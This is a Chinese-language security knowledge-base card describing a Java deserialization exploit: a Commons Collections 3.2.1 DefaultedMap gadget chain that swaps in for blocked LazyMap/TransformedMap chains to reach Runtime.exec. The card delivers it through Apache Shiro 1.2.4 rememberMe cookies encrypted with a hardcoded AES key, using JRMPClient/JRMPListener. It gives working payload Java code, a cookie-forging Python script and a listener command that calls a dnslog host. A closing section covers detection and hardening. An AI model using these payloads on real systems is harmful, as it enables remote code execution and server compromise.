---
id: web-java-deser-commonscollections-defaultedmap-tiedmapentry-chainedtransformer
title: Commons Collections 3.2.1 DefaultedMap 新 Map 链：LazyMap/TransformedMap 链被摘除后以 DefaultedMap.get 接替 CC5 的 BadAttributeValueExpException→TiedMapEntry→ChainedTransformer
type: scenario
domain: web
path: web/java/deserialization
technique: cc321-defaultedmap-tiedmapentry-chainedtransformer
tags:
- java
- deserialization
- gadget
- commons-collections
- defaultedmap
- tiedmapentry
- badattributevalue
- chainedtransformer
- blacklist-bypass
- shiro
- rememberme
- jrmp
cve: []
severity: high
confidence: high
status: verified
affected_versions: Commons Collections 3.2.1、Apache Shiro 1.2.4（原文 pom.xml 明确）
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1299
  verified_at: '2026-12-15T08:43:14+08:00'
  notes: 已对照原文全文核对：CC3.2.1 摘除 LazyMap/TransformedMap 后改用 DefaultedMap.decorate(innerMap, transformerChain)，BadAttributeValueExpException→TiedMapEntry→DefaultedMap.get→ChainedTransformer/InvokerTransformer 的 getObject PoC 与 rememberMe AES-CBC 生成脚本、JRMPClient/JRMPListener 投递命令均与原文一致；pom 明确 commons-collections-3.2.1 与 shiro 1.2.4，affected_versions 保留；已把“验证了该链”改为“使用该链的完整构造与投递方式”并把 ceye 表述改准确；dedup 与 CC5（LazyMap 版）为同入口换 Map 实现、触发条件为 LazyMap/TransformedMap 被摘除，理由成立；未实测
url: /docs/web/java/deserialization/web-java-deser-commonscollections-defaultedmap-tiedmapentry-chainedtransformer/
draft: false
kb_aliases:
- DefaultedMap 链
- DefaultedMap 反序列化
- TiedMapEntry DefaultedMap
- Commons Collections 新 Map 利用
- LazyMap 被拦截后的替代链
- CC3 DefaultedMap gadget
---

## 一句话结论

当 Commons Collections 的 LazyMap / TransformedMap 链被黑名单或摘除类的方式封死时，CC 3.2.1 中还剩一个与 LazyMap 行为等价的 Map——`DefaultedMap`：它在 `get(key)` 遇到 key 缺失时会调用可控的 `Transformer.transform(key)`。把 CC5 链中的 LazyMap 换成 `DefaultedMap.decorate(innerMap, transformerChain)`，沿用同一触发序列 `BadAttributeValueExpException.readObject → TiedMapEntry.toString → TiedMapEntry.getValue → DefaultedMap.get → ChainedTransformer.transform → InvokerTransformer.transform` 即可完成 RCE；原文在 Shiro 1.2.4（已知硬编码 AES 密钥的 rememberMe）+ JRMPClient/JRMPListener 二次投递环境中使用该链的完整构造与投递方式。

## 原理

- **链的挖掘思路**：先把 LazyMap 版利用链的调用流程归结为 6 步：`BadAttributeValueExpException.readObject → TiedMapEntry.toString → TiedMapEntry.getValue → LazyMap.get → ChainedTransformer.transform → InvokerTransformer.transform`。可见目标就是寻找一个“在 `get` 中调用 `transformer.transform` 且 transformer 可控”的 Map——CC 3.2.1 中存在满足该条件的 `DefaultedMap`，于是利用链与 LazyMap 版几乎一致，只是第 4 步换成了 `DefaultedMap.get`。
- **DefaultedMap 的侧效果**：`DefaultedMap`（commons-collections 3.2.1）继承 `AbstractMapDecorator`，内部持有一个 Transformer 型 default 值；`get(key)` 在内部 map 不含 key 时返回该 `Transformer.transform(key)`（与 `LazyMap.get` 的 `factory.transform(key)` 等价）。用 `DefaultedMap.decorate(innerMap, transformerChain)` 构造，内部 map 为空，查询 `"foo"` 必然缺失，transform 被调用。
- **触发入口（CC5 同款）**：`BadAttributeValueExpException.readObject()` 在无 SecurityManager 时对非 String 的 `val` 执行 `valObj.toString()`；`TiedMapEntry.toString()` 返回 `getKey() + "=" + getValue()`，`getValue()` 调 `map.get(key)`，进入 `DefaultedMap.get` → `ChainedTransformer.transform` → `InvokerTransformer` 链（`ConstantTransformer(Runtime.class)` → `InvokerTransformer("getMethod", "getRuntime")` → `InvokerTransformer("invoke")` → `InvokerTransformer("exec")`）执行命令。
- **构造时序防提前触发**：`ChainedTransformer` 先以 `new Transformer[]{ new ConstantTransformer(1) }` 占位构造，`new BadAttributeValueExpException(null)` 后反射把 `val` 字段设为 `TiedMapEntry`，最后才 `Reflections.setFieldValue(transformerChain, "iTransformers", transformers)` 写入真正的 transformer 数组，避免构造阶段提前触发。
- **为什么能绕过防护**：原文题目“非常暴力地摘除 LazyMap 和 TransformedMap 的链”，使 ysoserial 中基于这两个 Map 的 CC payload 全部不可用；但 `DefaultedMap` 不在被摘除/黑名单之列，且 CC 3.2.1 中其 `get` 的 Transformer 分支同样可序列化——同一入口 + 同一 transformer 链只需换一个 Map 实现即可复用。
- **原文的投递环境**：目标为 Shiro 1.2.4（pom.xml 中同时可见 commons-collections-3.2.1 与 shiro-1.2.4），rememberMe Cookie 用硬编码 AES 密钥加密。由于直接投递序列化 RCE payload 走不通（原文说明细节见 Orange 的 JRMP gadget 文章），改用 ysoserial 的 `JRMPClient` 作为 Cookie 内的序列化体先回连，再由攻击端 `ysoserial.exploit.JRMPListener` 用新增的 DefaultedMap payload 完成第二次反序列化；新 payload 需按 LazyMap 版写法改写并重新编译 ysoserial。
- **命名注意**：原文把其新增的 DefaultedMap payload 命名为 `CommonsCollections7`；官方 ysoserial 的 CommonsCollections7 是 Hashtable + TiedMapEntry + LazyMap，二者不是同一条链，对照资料时勿混淆。

## 触发条件

- 目标 classpath 为 commons-collections 3.2.1（DefaultedMap 可序列化、get 的 Transformer 分支可用），且有 Java 原生反序列化入口（原文为 Shiro 1.2.4 rememberMe + 已知硬编码密钥；其它反序列化入口同理）。
- LazyMap / TransformedMap 相关链被过滤或相关类被摘除，而 `BadAttributeValueExpException`、`TiedMapEntry`、`DefaultedMap`、`ChainedTransformer`、`InvokerTransformer` 未被拦截。
- 目标 JDK 的 `BadAttributeValueExpException.readObject` 仍对非 String 的 `val` 调用 `toString()`（较新 JDK 已收紧该 readObject 行为，需按目标 JDK 实测）。
- 若走 Shiro 路线且直接 payload 因类解析问题打不通，需目标可出网回连攻击者 JRMP 端口（原文用 JRMPListener 二次投递）。

## 利用步骤

1. 在 ysoserial 中参照 LazyMap 版 CommonsCollections 链新增 payload：`getObject` 里用 `DefaultedMap.decorate(innerMap, transformerChain)` 替代 `LazyMap.decorate(...)`，并反射把 `TiedMapEntry` 塞进 `BadAttributeValueExpException.val`，最后再写入真正的 `iTransformers`。
2. 重新编译 ysoserial（原文新增 payload 命名为 CommonsCollections7）。
3. 攻击端起 JRMPListener（默认用新链 payload）：`java -cp ysoserial-0.0.6-SNAPSHOT-BETA-all.jar ysoserial.exploit.JRMPListener 9999 CommonsCollections7 "curl http://<dnslog>/"`。
4. 用 Python 脚本生成 rememberMe Cookie：脚本调用 ysoserial 的 `JRMPClient`（参数为攻击者 JRMPListener 地址，原文变量名叫 command 但实际传入的是 JRMP 监听地址），把输出的序列化字节用目标硬编码 AES 密钥以 AES-CBC（随机 16 字节 IV 前置）加密并 base64，得到 `rememberMe=base64(IV+ciphertext)`。
5. 把 Cookie 替换进请求发送，触发 Shiro rememberMe 反序列化 `JRMPClient` → 回连 JRMPListener → 第二次反序列化执行 DefaultedMap 新链 → 命令执行。
6. 用 dnslog/回连确认利用是否成功（原文示例 payload 用 ceye 域名）。

## PoC

```java
// ysoserial 新增 payload getObject（DefaultedMap 版，原文）
public BadAttributeValueExpException getObject(final String command) throws Exception {
        final String[] execArgs = new String[] { command };
        final Transformer transformerChain = new ChainedTransformer(
            new Transformer[]{ new ConstantTransformer(1) });
        final Transformer[] transformers = new Transformer[] {
            new ConstantTransformer(Runtime.class),
            new InvokerTransformer("getMethod", new Class[] {
                String.class, Class[].class }, new Object[] {
                "getRuntime", new Class[0] }),
            new InvokerTransformer("invoke", new Class[] {
                Object.class, Object[].class }, new Object[] {
                null, new Object[0] }),
            new InvokerTransformer("exec",
                new Class[] { String.class }, execArgs),
            new ConstantTransformer(1) };
        final Map innerMap = new HashMap();
        final Map defaultedmap = DefaultedMap.decorate(innerMap, transformerChain);
        TiedMapEntry entry = new TiedMapEntry(defaultedmap, "foo");
        BadAttributeValueExpException val = new BadAttributeValueExpException(null);
        Field valfield = val.getClass().getDeclaredField("val");
        valfield.setAccessible(true);
        valfield.set(val, entry);
        Reflections.setFieldValue(transformerChain, "iTransformers", transformers);
        return val;
    }
```

```python
# 生成 Shiro rememberMe Cookie：JRMPClient 序列化体 + AES-CBC + base64(IV+ciphertext)
import sys, base64, uuid, subprocess
from Crypto.Cipher import AES

def encode_rememberme(addr):  # addr = 攻击者 JRMPListener 地址
    popen = subprocess.Popen(['java', '-jar', 'ysoserial-0.0.6-SNAPSHOT-BETA-all.jar',
                              'JRMPClient', addr], stdout=subprocess.PIPE)
    BS = AES.block_size
    pad = lambda s: s + ((BS - len(s) % BS) * chr(BS - len(s) % BS)).encode()
    key = "TWthODIwaVk4MmtpVTdkTg=="  # 换成目标硬编码 key
    iv = uuid.uuid4().bytes
    encryptor = AES.new(base64.b64decode(key), AES.MODE_CBC, iv)
    return base64.b64encode(iv + encryptor.encrypt(pad(popen.stdout.read())))

if __name__ == '__main__':
    print(encode_rememberme(sys.argv[1]))
```

```bash
# 攻击端 JRMPListener（payload 用新增的 DefaultedMap 链）
java -cp ysoserial-0.0.6-SNAPSHOT-BETA-all.jar ysoserial.exploit.JRMPListener 9999 CommonsCollections7 "curl http://<dnslog>/"
```

## 变体与关联

- 与 [[web-java-deser-commonscollections-cc5-badattribute-tostring]] 对比：入口与 transformer 链完全相同（BadAttributeValueExpException → TiedMapEntry → Map.get → ChainedTransformer），差异只在 Map 实现——本卡用 DefaultedMap 替代 LazyMap，用于 LazyMap/TransformedMap 链被黑名单摘除的场景。
- 与 [[web-java-deser-commonscollections-321-hashtable-fasthashmap-defaultedmap-traxfilter]] 对比：两者都利用 `DefaultedMap.get → Transformer.transform`，但那张卡入口为 `Hashtable.reconstitutionPut → FastHashMap.equals`（String hashCode 碰撞）且攻击段为 FactoryTransformer→InstantiateFactory→TrAXFilter→TemplatesImpl；本卡入口为 BAVE/TiedMapEntry、攻击段为 ChainedTransformer/InvokerTransformer。
- Shiro 投递部分关联：[[web-java-framework-shiro-550-hardcoded-key-deserialization]]（rememberMe 硬编码密钥基线）、[[web-java-framework-shiro-rememberme-jrmp-webapp-classloader-bridge]]（Shiro 1.2.4 直接投递类解析失败 → JRMPClient/JRMPListener 二次反序列化的机制说明）。
- 变体：LazyMap/TransformedMap 被摘除时可换 DefaultedMap；若 DefaultedMap 也被拦，可继续找其它"get→transform"的 Map/容器或改用其它攻击段（TemplatesImpl/TrAXFilter 等 sink）。
- 边界：commons-collections 3.2.2+ 默认禁止危险 functor 序列化（InvokerTransformer 等），链失效；JDK 版本若已收紧 BadAttributeValueExpException.readObject，入口也失效；JEP 290 白名单会拦截。

## 检测与防御

- 检测：反序列化流中出现 `BadAttributeValueExpException` + `TiedMapEntry` + `DefaultedMap` + `ChainedTransformer`/`InvokerTransformer` 的组合；Shiro rememberMe Cookie 异常长或触发回连；Web 进程向非常规端口发起 JRMP 连接。
- 修复：升级/移除 commons-collections 危险 functor（3.2.2+ 默认禁止不安全序列化）；消除不可信 Java 原生反序列化。
- 加固：自定义反序列化黑名单不能只列 LazyMap/TransformedMap（本例即被 DefaultedMap 绕过），应按"get→transform 的 Map 家族 + 危险 Transformer + BAVE/TiedMapEntry"整体覆盖；启用 JEP 290 `ObjectInputFilter` 白名单；Shiro 升级并配置强随机 rememberMe 密钥或关闭 rememberMe；限制服务器出站（尤其非业务 JRMP 端口）。
